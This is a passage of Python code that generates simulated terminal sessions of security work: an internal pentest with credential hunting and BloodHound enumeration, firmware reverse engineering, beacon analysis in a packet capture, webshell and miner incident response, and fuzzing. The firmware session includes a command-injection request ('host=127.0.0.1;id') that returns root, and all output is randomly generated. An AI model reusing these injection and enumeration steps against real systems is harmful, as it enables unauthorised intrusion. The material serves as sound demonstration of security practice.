            ("Drivers", "D", 0, 402), ("Office", "D", 0, 380), ("readme.txt", "A", 341, 380)]
    smb("ls", "\n".join(f"  {a:<34}{t:>3}{z:>9}  {day(k)}" for a, t, z, k in rows)
        + f"\n\n\t\t{R.randint(60, 120) * 262144} blocks of size 4096. {R.randint(9000000, 14000000)} blocks available")
    kbs = R.uniform(20, 60)
    smb("get deploy-agent.ps1", f"getting file \\deploy-agent.ps1 of size 2214 as deploy-agent.ps1 ({kbs:.1f} KiloBytes/sec) (average {kbs:.1f} KiloBytes/sec)")
    smb("exit")
    sh.cmd("grep -niE 'pass|cred|user' deploy-agent.ps1", (2, 5))
    m = lambda x: c("1;31", x)
    sh.out(f"{c('32', '8')}{c('36', ':')}# run as a domain {m('user')} with local admin on the target")
    sh.out(f"{c('32', '14')}{c('36', ':')}${m('cred')} = Get-{m('Cred')}ential -Message 'Backup agent service account'")
    sh.cmd("# prompts for it. good for them", (3, 7))
    sh.cmd(f"bloodhound-python -d {w.dom} -u svc_portal -p '{w.ldap_pw}' -ns {w.dc} -c DCOnly --zip", (4, 9))
    sh.wait(.8, 1.4)
    t0 = sh.t.t
    n = 13 + 2
    for m_, dl in ((f"Found AD domain: {w.dom}", .4), ("Getting TGT for user", .5), (f"Connecting to LDAP server: {w.fqdn('dc01')}", .8),
                   ("Found 1 domains", .2), ("Found 1 domains in the forest", .4), (f"Connecting to LDAP server: {w.fqdn('dc01')}", .6),
                   (f"Found {n} users", .5), ("Found 57 groups", .5), ("Found 4 gpos", .3), ("Found 9 ous", .3), ("Found 19 containers", .3),
                   (f"Found {len(w.ip) + 3} computers", .6), ("Found 0 trusts", .3)):
        sh.out("INFO: " + m_, dl)
    sh.out(f"INFO: Done in 00M {int(sh.t.t - t0):02d}S")
    sh.out(f"INFO: Compressing output into {sh.t.fmt('%Y%m%d%H%M%S')}_bloodhound.zip")


def report(sh, w):
    sh.show_notes()
    text = (f"# {w.Org} internal penetration test, summary", "",
               "Starting from a VPN account with no privileges, we reached domain admin",
               "in one evening. No software exploit was needed at any point.", "",
               "1. HIGH   staging site exposes its git history, including a password",
               "2. HIGH   root cron job on the portal can be edited by a normal user",
               "3. HIGH   domain admin account used as a service account on sql01",
               "4. MEDIUM weak password on svc_sql, cracked on a laptop in minutes",
               "5. LOW    metrics port 9100 open to the whole network", "",
               "Fixing 3 breaks the chain. Do that one first.")
    sh.vim("report.md", list(text))
    sh.cmd("wc -w report.md", (3, 6))
    sh.out(f"{len(' '.join(text).split())} report.md")


# -- campaign 2: taking router firmware apart -------------------
def firmware(sh, w):
    model = R.choice(["RX", "WN", "AP"]) + str(R.randint(12, 99)) + "00"
    ver = f"{R.randint(1, 3)}.{R.randint(0, 9)}.{R.randint(1, 30)}"
    fw = f"{model}_v{ver}.bin"
    built = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(sh.t.t - R.randint(300, 900) * 86400 - R.randint(0, 40000)))
    ksz = R.randint(1500000, 1800000)
    sq = 1835008
    ssz = R.randint(6100000, 7900000)
    size = sq + (ssz // 65536 + 1) * 65536
    sh.start_notes(f"# {model} {ver}, stock image from the vendor site")
    sh.cd(f"cd ~/re/«{model.lower()}»", f"~/re/{model.lower()}")
    sh.cmd("ls -l")
    day = time.strftime("%b %e %H:%M", time.localtime(sh.t.t - 90000))
    sh.lines(f"total {size // 1024 + 4}\n-rw-r--r--. 1 {sh.user} {sh.user} {size} {day} {fw}\n-rw-r--r--. 1 {sh.user} {sh.user}     {len(sh.log[0]) + 1:>4} {day} notes.md")
    sh.cmd(f"sha256sum {fw[:3]}«{fw[3:]}»")
    sh.wait(.05, .1)
    sh.out(f"{hx(64)}  {fw}")
    sh.cmd(f"binwalk -e {fw[:3]}«{fw[3:]}»")
    sh.wait(1, 2)
    sh.out("\nDECIMAL       HEXADECIMAL     DESCRIPTION\n" + "-" * 80)
    sh.wait(.3, .6)
    sh.out(f"0             0x0             uImage header, header size: 64 bytes, header CRC: 0x{hx(8).upper()}, created: {built}, image size: {ksz} bytes, Data Address: 0x80008000, Entry Point: 0x80008000, data CRC: 0x{hx(8).upper()}, OS: Linux, CPU: ARM, image type: OS Kernel Image, compression type: none, image name: \"Linux-4.4.60\"")
    sh.wait(.6, 1.6)
    x = R.randint(14000, 19000)
    sh.out(f"{x:<14}{hex(x).upper().replace('0X', '0x'):<16}gzip compressed data, maximum compression, from Unix, last modified: 1970-01-01 00:00:00 (null date)")
    sh.wait(1, 2)
    sh.out(f"{sq:<14}{'0x1C0000':<16}Squashfs filesystem, little endian, version 4.0, compression:xz, size: {ssz} bytes, {R.randint(1100, 1900)} inodes, blocksize: 262144 bytes, created: {built}")
    sh.wait(1, 2)
    sh.out()
    sh.cmd(f"cd _{fw[:3]}«{fw[3:]}.extracted/squashfs-root/» && ls")
    sh.cwd += f"/_{fw}.extracted/squashfs-root"
    sh.out(ls_dirs(["bin/", "dev/", "etc/", "lib/", "mnt/", "overlay/", "proc/", "rom/", "root/", "sbin/", "sys/", "tmp/", "usr/", "var/", "www/"]))
    sh.cmd("cat etc/passwd etc/shadow", (3, 6))
    salt = "".join(R.choice("abcdefghijkmnpqrstuvwxyzABCDEFGH23456789") for _ in range(8))
    md = "".join(R.choice("abcdefghijkmnpqrstuvwxyzABCDEFGHJKLM./0123456789") for _ in range(22))
    sh.lines(f"""
root:x:0:0:root:/root:/bin/ash
daemon:*:1:1:daemon:/var:/bin/false
network:*:101:101:network:/var:/bin/false
nobody:*:65534:65534:nobody:/var:/bin/false
support:x:0:0:support:/tmp:/bin/ash
root:$1${salt}${md}:18262:0:99999:7:::
daemon:*:0:0:99999:7:::
network:*:0:0:99999:7:::
nobody:*:0:0:99999:7:::
support:$1${salt[::-1]}${md[::-1]}:18262:0:99999:7:::""")
    sh.echo_note("second uid 0 account: support", "../../notes.md")
    sh.cmd("find . -name '*.cgi' -o -name '*httpd*' | xargs file")
    sh.wait(.1, .3)
    arm = "ELF 32-bit LSB executable, ARM, EABI5 version 1 (SYSV), dynamically linked, interpreter /lib/ld-musl-arm.so.1, stripped"
    sh.lines(f"""
./etc/init.d/uhttpd:         POSIX shell script, ASCII text executable
./usr/sbin/uhttpd:           {arm}
./www/cgi-bin/diag.cgi:      {arm}
./www/cgi-bin/luci.cgi:      Lua script, ASCII text executable
./www/cgi-bin/upload.cgi:    {arm}""")
    sh.cmd("strings -n 6 www/cgi-bin/di«ag.cgi» | grep -iE 'ping|sh|%s|/tmp'", (3, 7))
    sh.lines("ping -c 4 %s > /tmp/diag.out 2>&1\ntraceroute -m 15 %s > /tmp/diag.out 2>&1\n/tmp/diag.out\npublish_result\nQUERY_STRING")
    sh.cmd("arm-linux-gnu-objdump -T www/cgi-bin/diag.cgi | grep -E 'system|popen|sprintf|getenv|strstr'", (4, 9))
    sh.lines("""
00000000      DF *UND*  00000000              snprintf
00000000      DF *UND*  00000000              getenv
00000000      DF *UND*  00000000              system
00000000      DF *UND*  00000000              strstr""")
    a = 0x10000 + R.randint(0x600, 0x1f00) // 4 * 4
    sh.cmd(f"arm-linux-gnu-objdump -d --no-show-raw-insn --start-address={a:#x} www/cgi-bin/diag.cgi | head -60", (4, 9))
    sh.wait(.1, .3)
    sh.out("\nwww/cgi-bin/diag.cgi:     file format elf32-littlearm\n\n\nDisassembly of section .text:\n")
    sh.out(f"{a:08x} <.text+{a - 0x10560:#x}>:")
    plt = lambda n: f"{0x10400 + n * 12:x} <{('getenv', 'strstr', 'snprintf', 'system', 'fopen', 'strchr')[n]}@plt>"
    ins = [("push", "{r4, r5, r6, lr}"), ("sub", "sp, sp, #264\t@ 0x108"), ("ldr", "r0, [pc, #100]\t@ {:x}|27"),
           ("bl", plt(0)), ("subs", "r4, r0, #0"), ("beq", "{:x}|25"), ("ldr", "r1, [pc, #88]\t@ {:x}|28"),
           ("bl", plt(1)), ("cmp", "r0, #0"), ("beq", "{:x}|25"), ("add", "r5, r0, #5"), ("mov", "r1, #38\t@ 0x26"),
           ("mov", "r0, r5"), ("bl", plt(5)), ("cmp", "r0, #0"), ("movne", "r3, #0"), ("strbne", "r3, [r0]"),
           ("mov", "r3, r5"), ("ldr", "r2, [pc, #44]\t@ {:x}|29"), ("mov", "r1, #256\t@ 0x100"), ("mov", "r0, sp"),
           ("bl", plt(2)), ("mov", "r0, sp"), ("bl", plt(3)), ("b", "{:x}|26"), ("mvn", "r0, #0"),
           ("add", "sp, sp, #264\t@ 0x108"), ]
    # epilogue + literal pool: fix maps each ldr to its word after 'pop'
    ins.append(("pop", "{r4, r5, r6, pc}"))
    fix = {2: 28, 6: 29, 18: 30}
    for i, (op, arg) in enumerate(ins):
        if "|" in arg:
            txt, tgt = arg.split("|")
            tgt = fix.get(i, int(tgt))
            txt = re.sub(r"#\d+", f"#{(tgt - i - 2) * 4}", txt)
            arg = txt.format(a + tgt * 4)
        sh.out(f"   {a + i * 4:x}:\t{op}\t{arg}")
    for i, off in enumerate((0x1a4, 0x1b4, 0x1bc)):
        sh.out(f"   {a + (28 + i) * 4:x}:\t.word\t0x{0x11000 + off:08x}")
    sh.notes([f"diag.cgi @ {a:#x}: host= param goes from QUERY_STRING to snprintf to system()",
              "cut at '&', no other filtering. need to check if auth is done in uhttpd or not at all"], "../../notes.md")
    sh.cmd("grep -rn cgi etc/config/«uhttpd»", (2, 5))
    sh.out(f"{c('32', '20')}{c('36', ':')}\toption {c('1;31', 'cgi')}_prefix\t'/{c('1;31', 'cgi')}-bin'")
    sh.cmd("grep -rnE 'auth|realm' etc/config/uhttpd", (2, 5))
    sh.cmd("cp /usr/bin/qemu-arm-static . && sudo chroot . ./qemu-arm-static /usr/sbin/uhttpd -f -p 8080 -h /www", (5, 10))
    sh.secret(f"[sudo] password for {sh.user}: ")
    sh.sudo_until = sh.t.t + 300
    sh.out("nvram_open: /dev/nvram: No such file or directory", .3)
    sh.out("uhttpd: failed to read board config, using defaults")
    sh.wait(14, 28)
    sh.out("^C")
    sh.cd("cd ../..", f"~/re/{model.lower()}")
    sh.echo_note("starts under qemu but wants /dev/nvram. stub it")
    sh.cmd("cat > nvram.c", (5, 10))
    for ln in ("#include <string.h>", "", "int nvram_open(void) { return 3; }", "char *nvram_get(const char *k)", "{",
               '    if (!strcmp(k, "lan_ipaddr")) return "127.0.0.1";', '    if (!strcmp(k, "http_enable")) return "1";', '    return "";', "}"):
        sh.wait(.2, 1.2)
        sh.type(ln)
        sh.out()
    sh.wait(.4, .9)
    root = f"_{fw}.extracted/squashfs-root"
    sh.cmd(f"arm-linux-gnu-gcc -shared -fPIC -nostdlib -o _{fw[:2]}«{fw[2:]}.extracted/squashfs-root»/tmp/nvram.so nvram.c", (2, 5))
    sh.wait(.5, 1.2)
    lib = R.randrange(100, 900)
    sh.out(f"/usr/bin/arm-linux-gnu-ld: /tmp/cc{hx(6)}.o: in function `nvram_get':\nnvram.c:(.text+0x{lib & ~3:x}): undefined reference to `strcmp'\ncollect2: error: ld returned 1 exit status")
    sh.cmd("# right, -nostdlib with -z defs. just let musl resolve it", (4, 9))
    sh.cmd(f"«arm-linux-gnu-gcc -shared -fPIC -nostdlib» -Wl,-z,undefs -o {root}/tmp/nvram.so nvram.c", (2, 4))
    sh.wait(.5, 1.2)
    sh.cmd(f"sudo chroot {root} ./qemu-arm-static -E LD_PRELOAD=/tmp/nvram.so /usr/sbin/uhttpd -f -p 8080 -h /www &", (3, 7))
    job = R.randint(20000, 90000)
    sh.out(f"[1] {job}")
    sh.wait(1.5, 3)
    sh.cmd("curl -si 'http://127.0.0.1:8080/cgi-bin/diag.cgi?host=127.0.0.1'", (3, 6))
    sh.wait(3.1, 3.6)
    sh.out("HTTP/1.1 200 OK\nConnection: Keep-Alive\nTransfer-Encoding: chunked\nContent-Type: text/plain\n\nPING 127.0.0.1 (127.0.0.1): 56 data bytes")
    ms = [R.uniform(.3, 1.4) for _ in range(4)]
    for i, m in enumerate(ms):
        sh.out(f"64 bytes from 127.0.0.1: seq={i} ttl=64 time={m:.3f} ms")
    sh.out(f"\n--- 127.0.0.1 ping statistics ---\n4 packets transmitted, 4 packets received, 0% packet loss\nround-trip min/avg/max = {min(ms):.3f}/{sum(ms) / 4:.3f}/{max(ms):.3f} ms")
    sh.cmd("# 200 without a session cookie. so no login needed", (4, 8))
    sh.cmd("«curl -si 'http://127.0.0.1:8080/cgi-bin/diag.cgi?host=127.0.0.1»;id' | tail -1", (3, 7))
    sh.wait(3.1, 3.6)
    sh.out("uid=0(root) gid=0(root)")
    sh.cmd("sudo kill %1", (4, 8))
    sh.out("kill: cannot find process \"%1\"")
    sh.cmd("sudo pkill -f qemu-arm-static", (1, 3))
    sh.out(f"[1]+  Terminated              sudo chroot {root} ./qemu-arm-static -E LD_PRELOAD=/tmp/nvram.so /usr/sbin/uhttpd -f -p 8080 -h /www")
    sh.notes(["confirmed in emulation: command injection in diag.cgi, root, no login",
              "only reachable from the LAN side by default. check the guest wifi",
              "report to the vendor, 90 days, keep the details out of the ticket title"])
    sh.show_notes()


# -- campaign 3: suspicious traffic in a capture ----------------------------
def capture(sh, w):
    host = f"{w.net}.{R.randint(100, 250)}"
    pc = f"ws-{R.randint(100, 499)}"
    bad = R.choice(["cdn-telemetry", "sync-metrics", "static-assets", "update-relay"]) + ".example"
    dst = R.choice(["203.0.113.", "198.51.100."]) + str(R.randint(4, 250))
    period = R.choice([30, 60, 45])
    base = sh.t.t - 86400 - R.randint(0, 20000)
    cap = f"{pc}-{time.strftime('%m%d', time.localtime(base))}.pcapng"
    sh.cd("cd ~/cases/«" + w.org + "»", "~/cases/" + w.org)
    sh.start_notes(f"# {pc}, odd outbound traffic")
    sh.cmd(f"capinfos -Tmu {cap}", abort=True)
    sh.cmd(f"capinfos -cuae {cap}", (1, 2))
    sh.wait(.6, 1.2)
    span = R.randint(6400, 7200)
    stamp = lambda s: time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(s)) + f".{R.randint(0, 999999999):09d}"
    sh.lines(f"""
File name:           {cap}
Number of packets:   {R.randint(180, 420)} k
Capture duration:    {span}.{R.randint(100000000, 999999999)} seconds
First packet time:   {stamp(base)}
Last packet time:    {stamp(base + span)}""")
    sh.cmd(f"tshark -r {cap} -q -z conv,ip | head -16", (2, 5))
    sh.wait(2.5, 5)
    n = span // period
    sh.lines("""
================================================================================
IPv4 Conversations
Filter:<No Filter>
                                               |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                               | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |""")
    rows = [(host, w.ip["fs01"], R.randint(60000, 90000)), (host, w.dc, R.randint(9000, 20000)),
            (host, dst, n * 14)]
    rows += [(host, w.ip[h], R.randint(300, 2500)) for h in ("wsus01", "print01", "sql01")]
    for s, d, fr in sorted(rows, key=lambda r: -r[2]):
        x = int(fr * R.uniform(.45, .55))
        kb = lambda k, m: f"{k * m // 1000} kB"
        b1, b2 = R.randint(180, 900), R.randint(120, 500)
        sh.out(f"{s:<20} <-> {d:<20}  {x:>7} {kb(x, b1):>8} {fr - x:>8} {kb(fr - x, b2):>8} {fr:>8} {(x * b1 + (fr - x) * b2) // 1000:>5} kB {R.uniform(.1, 30):>14.6f} {span - R.uniform(20, 90):>14.4f}")
    sh.cmd(f"tshark -r {cap} -Y 'ip.dst=={dst} && tls.handshake.type==1' -T fields -e frame.time_relative -e tls.handshake.extensions_server_name | head -20", (5, 11))
    sh.wait(2.5, 4.5)
    t = R.uniform(5, 40)
    ts = []
    for _ in range(20):
        ts.append(t)
        sh.out(f"{t:.9f}\t{bad}")
        t += period + R.uniform(-1.4, 1.4)
    sh.cmd(f"«tshark -r {cap} -Y 'ip.dst=={dst} && tls.handshake.type==1' -T fields -e frame.time_relative» | awk 'NR>1{{d=$1-p; s+=d; q+=d*d; n++}} {{p=$1}} END{{m=s/n; print n, m, sqrt(q/n-m*m)}}'", (6, 12))
    sh.wait(2.5, 4.5)
    sh.out(f"{n - 2} {period + R.uniform(-.02, .02):.4f} {R.uniform(.78, .84):.6f}")
    ja3 = hx(32)
    sh.cmd(f"«tshark -r {cap} -Y 'ip.dst=={dst} && tls.handshake.type==1' -T fields -e »tls.handshake.ja3 | sort | uniq -c", (4, 9))
    sh.wait(2.5, 4.5)
    sh.out(f"{n - 1:>7} {ja3}")
    sh.cmd(f"tshark -r {cap} -Y 'dns.qry.name contains \"{bad.split('.')[0]}\"' | head -6", (3, 7))
    sh.wait(2.5, 4.5)
    fr, tt = R.randint(200, 900), ts[0] - .08
    for i in range(3):
        q = hx(4)
        sh.out(f"{fr:>6} {tt:>12.6f} {host} → {w.dc} DNS {len(bad) + 60} Standard query 0x{q} A {bad}")
        sh.out(f"{fr + 1:>6} {tt + .021:>12.6f} {w.dc} → {host} DNS {len(bad) + 76} Standard query response 0x{q} A {bad} A {dst}")
        fr += R.randint(4000, 9000)
        tt += 600 + R.uniform(0, period)
    sh.cmd(f"mkdir zeek && cd zeek && zeek -Cr ../{cap} && ls", (4, 8))
    sh.cwd += "/zeek"
    sh.wait(5, 9)
    sh.out("conn.log  dns.log  files.log  http.log  kerberos.log  ntp.log  packet_filter.log  smb_files.log  ssl.log  weird.log  x509.log")
    sh.cmd(f"zeek-cut -d ts id.orig_p duration orig_bytes resp_bytes conn_state id.resp_h < conn.log | grep {dst} | head -12", (4, 9))
    for i, x in enumerate(ts[:12]):
        o, q = (517, 3104) if i % 9 else (R.randint(1900, 2600), R.randint(20000, 90000))
        sh.out(f"{time.strftime('%Y-%m-%dT%H:%M:%S%z', time.localtime(base + x))}\t{49800 + i * 3}\t0.{R.randint(110000, 190000)}\t{o}\t{q}\tSF\t{c('1;31', dst)}")
    sh.cmd("# same 517 out / 3104 back every time, except when it gets work", (6, 12))
    sh.cmd(f"zeek-cut server_name version subject issuer validation_status < ssl.log | grep {bad.split('.')[0]} | sort -u", (3, 7))
    sh.out(f"{c('1;31', bad.split('.')[0])}.example\tTLSv12\tCN={bad}\tCN={bad}\tself-signed certificate")
    sh.cd("cd ..", "~/cases/" + w.org)
    sh.cmd(f"zcat fw-*.log.gz | grep {dst} | awk '{{print $5}}' | sort | uniq -c | sort -rn", (6, 12))
    sh.wait(3, 6)
    others = [f"{w.net}.{R.randint(100, 250)}" for _ in range(2)]
    for cnt, src in sorted([(n * 11, host), (R.randint(200, 900), others[0]), (R.randint(12, 90), others[1])], reverse=True):
        sh.out(f"{cnt:>7} SRC={src}")
    sh.cmd("vi«m» iocs.csv", (3, 6), abort=True)
    sh.cmd("cat >> iocs.csv", (1, 3))
    for ln in (f"domain,{bad},beacon {period}s jitter <1s", f"ip,{dst},443/tcp", f"ja3,{ja3},single client", "cert,self-signed,cn equals sni", f"host,{others[0]},same dst - check"):
        sh.wait(.6, 2)
        sh.type(ln.replace(ja3, f"«{ja3}»"))
        sh.out()
    sh.wait(.4, 1)
    sh.cmd("git commit -qam 'iocs from " + pc + "' && git log --oneline -1", (2, 4))
    sh.out(c("33", hx(7) + " (") + c("1;36", "HEAD") + c("33", " -> ") + c("1;32", "main") + c("33", ")") + f" iocs from {pc}")
    sh.notes([f"{host} calls {bad} every {period}s, {n - 1} times in the capture",
              "mostly empty check-ins, a few larger answers. that is tasking",
              f"{others[0]} talks to the same address. isolate both, image memory first",
              "do not block the ip yet, wait for the go from the client"])
    sh.show_notes()


# -- campaign 4: a compromised Linux server ---------------------------------
def incident(sh, w):
    n = R.randint(2, 9)
    box, ip = f"web{n:02d}", f"{w.net}.{R.randint(20, 90)}"
    pid = R.randint(210000, 980000)
    c2 = R.choice(["203.0.113.", "198.51.100."]) + str(R.randint(4, 250))
    src = f"192.0.2.{R.randint(4, 250)}"
    t_in = sh.t.t - R.randint(9, 30) * 3600
    at = lambda f, off=0: time.strftime(f, time.localtime(t_in + off))
    php = R.choice(["thumb", "cache", "loader", "img"]) + "_" + hx(4) + ".php"
    sha = hx(64)
    sh.start_notes(f"# {box}.{w.dom} - triage, started {sh.t.fmt('%Y-%m-%d %H:%M')}")
    sh.cd("mkdir -p cases/" + w.org + " && cd $_", "~/cases/" + w.org)
    sh.cmd(f"ssh root@{box}.{w.dom}")
    sh.wait(.6, 1.4)
    sh.out(f"Last login: {time.strftime('%a %b %e %H:%M:%S %Y', time.localtime(sh.t.t - R.randint(5000, 90000)))} from {w.me}")
    sh.remote = f"[root@{box} ~]# "
    sh.cmd("w", (1, 2))
    up = R.randint(40, 300)
    sh.lines(f"""
 {sh.t.fmt('%H:%M:%S')} up {up} days,  {R.randint(1, 9)}:{R.randint(10, 59)},  1 user,  load average: 3.{R.randint(80, 99)}, 3.{R.randint(80, 99)}, 3.{R.randint(70, 95)}
USER     TTY        LOGIN@   IDLE   JCPU   PCPU WHAT
root     pts/0     {sh.t.fmt('%H:%M')}    0.00s  0.02s  0.00s w""")
    sh.cmd("ps -eo user,pid,ppid,pcpu,etime,args --sort=-pcpu | head -8", (2, 5))
    age = int(sh.t.t - t_in)
    et = (f"{age // 86400}-" if age >= 86400 else "") + time.strftime("%H:%M:%S", time.gmtime(age % 86400))
    sh.out(f"{'USER':<8} {'PID':>7} {'PPID':>7} %CPU {'ELAPSED':>11} COMMAND")
    for u, p, pp, cpu, e, a in (("apache", pid, 1, 389, et, "[kworker/u9:2-events]"),
                                ("mysql", 1204, 1, 1.8, f"{up}-04:11:09", "/usr/libexec/mariadbd --basedir=/usr"),
                                ("apache", 88121, 1377, .6, "1-02:14:55", "php-fpm: pool www"),
                                ("apache", 88124, 1377, .5, "1-02:14:55", "php-fpm: pool www"),
                                ("root", 1377, 1, .1, f"{up}-04:11:07", "php-fpm: master process (/etc/php-fpm.conf)"),
                                ("root", 1381, 1, .1, f"{up}-04:11:07", "/usr/sbin/httpd -DFOREGROUND"),
                                ("root", 1, 0, .0, f"{up}-04:11:31", "/usr/lib/systemd/systemd --switched-root --system")):
        sh.out(f"{u:<8} {p:>7} {pp:>7} {cpu:>4} {e:>11} {a}")
    sh.cmd("# kernel thread owned by apache, sure", (4, 8))
    sh.cmd(f"ls -l /proc/{pid}/exe /proc/{pid}/cwd", (1, 3))
    stamp = sh.t.fmt("%b %e %H:%M")
    sh.out(f"lrwxrwxrwx. 1 apache apache 0 {stamp} {c('1;36', f'/proc/{pid}/cwd')} -> {c('1;34', '/dev/shm/.x')}")
    sh.out(f"lrwxrwxrwx. 1 apache apache 0 {stamp} {c('1;31', f'/proc/{pid}/exe')} -> '/dev/shm/.x/kw (deleted)'")
    sh.cmd(f"mkdir -m 700 /root/ir && cp /proc/{pid}/exe /root/ir/kw.bin && sha256sum /root/ir/kw.bin", (2, 5))
    sh.out(f"{sha}  /root/ir/kw.bin")
    sh.cmd("file /root/ir/kw.bin")
    sh.out("/root/ir/kw.bin: ELF 64-bit LSB executable, x86-64, version 1 (GNU/Linux), statically linked, stripped")
    sh.cmd(f"tr '\\0' '\\n' < /proc/{pid}/environ", (2, 4))
    sh.lines(f"USER=apache\nHOME=/usr/share/httpd\nPWD=/var/www/app/public/uploads\nSCRIPT_FILENAME=/var/www/app/public/uploads/{php}\nREMOTE_ADDR={src}\nREQUEST_METHOD=POST\nOLDPWD=/")
    sh.cmd(f"ss -tnp | grep {pid}", (3, 7))
    sh.out(f"ESTAB 0      0        {ip}:{R.randint(33000, 60000)}      {c2}:443   users:((\"kworker/u9:2-ev\",pid={c('1;31', str(pid))},fd=6))")
    sh.cmd("ls -la --time-style=full-iso /var/www/app/public/uploads | tail -5", (2, 5))
    ns = lambda: f"{R.randint(0, 999999999):09d}"
    for f, sz, off in (("banner-2.webp", 48122, -9e6), ("catalog.pdf", 1893220, -5e6), ("team.jpg", 220871, -2e6), (php, R.randint(1800, 4400), 0)):
        sh.out(f"-rw-r--r--. 1 apache apache {sz:>8} {at('%Y-%m-%d %H:%M:%S', off)}.{ns()} {at('%z', off)} {f}")
    sh.cmd(f"grep {php[:4]}«{php[4:]}» /var/log/httpd/access_log | head", (2, 5))
    ua = '"Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"'
    o = 2
    for i in range(7):
        st, sz = (200, R.randint(20, 9000)) if i else (200, 0)
        sh.out(f"{src} - - [{at('%d/%b/%Y:%H:%M:%S %z', o)}] \"{'POST' if i else 'GET'} /uploads/{c('1;31', php)} HTTP/1.1\" {st} {sz} \"-\" {ua}")
        o += R.randint(4, 90)
    sh.cmd(f"grep '^{src} ' /var/log/httpd/access_log | awk '{{print $6, $7, $9}}' | sort | uniq -c | sort -rn | head -8", (3, 7))
    sh.wait(.4, .9)
    for k, l in ((R.randint(60, 140), f'"POST /uploads/{php} 200'), (31, '"POST /admin/login 302'), (12, '"GET /admin/media 200'),
                 (4, '"POST /admin/media/upload 415'), (1, '"POST /admin/media/upload 201'), (1, '"GET /robots.txt 200')):
        sh.out(f"{k:>7} {l}")
    sh.cmd("# 415 four times, then 201. upload filter bypass", (4, 9))
    sh.cmd("crontab -l -u apache; ls /var/spool/cron", (2, 5))
    sh.lines("no crontab for apache")
    sh.cmd("find /etc/systemd /usr/lib/systemd /etc/cron* /root/.ssh /home -newermt '-3 days' -type f 2>/dev/null", (3, 6))
    sh.wait(.5, 1.2)
    sh.cmd("rpm -Va --nomtime 2>/dev/null | grep -v ' c '", (3, 6))
    sh.wait(18, 32)
    sh.cmd("journalctl _UID=48 --since '-2 days' --no-pager | tail -4", (2, 5))
    sh.wait(.3, .8)
    j = at("%b %d %H:%M:", 60)
    for s_, m in ((11, "sudo[%d]:   apache : command not allowed ; PWD=/dev/shm/.x ; USER=root ; COMMAND=/bin/sh"),
                  (14, "su[%d]: pam_unix(su-l:auth): authentication failure; logname= uid=48 euid=0 tty= ruser=apache rhost=  user=root"),
                  (19, "su[%d]: pam_unix(su-l:auth): authentication failure; logname= uid=48 euid=0 tty= ruser=apache rhost=  user=root")):
        sh.out(f"{j}{s_} {box} " + m % (pid + s_ * 3))
    sh.cmd("# tried root and failed. no persistence, contained to apache", (4, 8))
    sh.cmd(f"kill -STOP {pid}", (2, 4))
    sh.cmd(f"nft insert rule inet filter output ip daddr {c2} log prefix '\"ir-c2 \"' drop", (2, 5))
    sh.cmd(f"gcore -o /root/ir/core {pid} 2>/dev/null | tail -1", (2, 5))
    sh.wait(4, 8)
    sh.out(f"Saved corefile /root/ir/core.{pid}")
    sh.cmd(f"strings -n 8 /root/ir/core.{pid} | grep -E 'pool|stratum|wallet|{c2}' | sort -u | head", (2, 5))
    sh.wait(1, 2)
    sh.lines(f"{c2}:443\n\"algo\":\"rx/0\",\"url\":\"{c2}:443\",\"user\":\"{box}\",\"keepalive\":true\npool-relay handshake ok")
    sh.cmd(f"tar czf /root/ir.tgz -C / root/ir var/log/httpd var/log/secure var/www/app/public/uploads/{php}", (3, 7))
    sh.wait(3, 7)
    sh.cmd("exit", (1, 2))
    sh.out(f"logout\nConnection to {box}.{w.dom} closed.")
    sh.remote = None
    sh.cmd(f"scp root@{box}.{w.dom}:ir.tgz .")
    sh.wait(.6, 1.2)
    mb = R.randint(41, 95)
    for pct in (0, 24, 51, 83, 100):
        sh.out(f"\r{'ir.tgz':<44}{pct:>3}% {mb * pct // 100:>4}MB  {R.uniform(9, 12):.1f}MB/s   {f'00:0{(100 - pct) // 14 + 1} ETA' if pct < 100 else '00:05     '}", end="")
        sh.wait(1)
    sh.out()
    sh.notes([f"entry: /admin/media/upload from {src}, {at('%Y-%m-%d %H:%M')}, valid admin session",
              f"webshell uploads/{php} -> miner in /dev/shm/.x, fake kworker name",
              f"c2/pool {c2}:443, blocked in nft. process stopped, not killed",
              "su/sudo attempts failed, rpm -Va clean, no cron or units",
              "todo: whose admin account was that? 31 logins from one ip"])
    sh.cmd(f"echo '{sha}  kw.bin' >> iocs.txt", (2, 5))
    sh.show_notes()


# -- campaign 5: fuzzing a parser until it breaks ---------------------------
def fuzzing(sh, w):
    lib = R.choice(["tlv", "atom", "chunk", "frame"])
    root = f"/home/{sh.user}/src/lib{lib}"
    ln = R.randint(74, 120)
    size = R.choice([6, 10, 12, 14])
    data = bytes([0x54, 0x4c, R.randint(1, 4), R.randint(1, 9)] + [R.randint(0, 255) for _ in range(size - 6)] + [0x82, 0xff])
    crash = "crash-" + hx(40)
    sh.start_notes(f"# lib{lib} fuzzing")
    sh.cd(f"cd src/li«b{lib}»", f"~/src/lib{lib}")
    sh.cmd("git status -sb && ls")
    sh.out(f"## {c('32', 'main')}...{c('31', 'origin/main')}")
    sh.out(ls_dirs(["corpus/", "fuzz/", "include/", "LICENSE", "Makefile", "README.md", "src/", "tests/"]))
    sh.cmd(f"wc -l src/*.c fuzz/*.c", (2, 4))
    a, b = R.randint(300, 600), R.randint(120, 260)
    sh.lines(f"{b:>5} src/buf.c\n{a:>5} src/{lib}.c\n   21 fuzz/fuzz_{lib}.c\n{a + b + 21:>5} total")
    sh.cmd(f"cat fuzz/fuzz_{lib}.c", (1, 3))
    sh.lines(f"""
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include "{lib}.h"

int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size)
{{
    /* exact-size copy so that ASan sees off-by-one reads */
    uint8_t *buf = malloc(size ? size : 1);
    struct {lib}_node *n;

    if (!buf)
        return 0;
    memcpy(buf, data, size);
    n = {lib}_parse(buf, size);
    if (n)
        {lib}_free(n);
    free(buf);
    return 0;
}}
""")
    build = f"clang -g -O1 -fsanitize=fuzzer,address -Iinclude fuzz/fuzz_{lib}.c src/*.c -o fuzz_{lib}"
    sh.cmd(build, (5, 11))
    sh.wait(2, 4)
    sh.cmd(f"./fuzz_{lib} corpus/", (1, 3))
    cov = fuzz_run(sh, 121, R.randint(26, 40), R.uniform(55, 100))
    pid = R.randint(20000, 90000)
    r = 0x502000000000 + R.randrange(0x400, 0xf00, 0x20) + 0x10
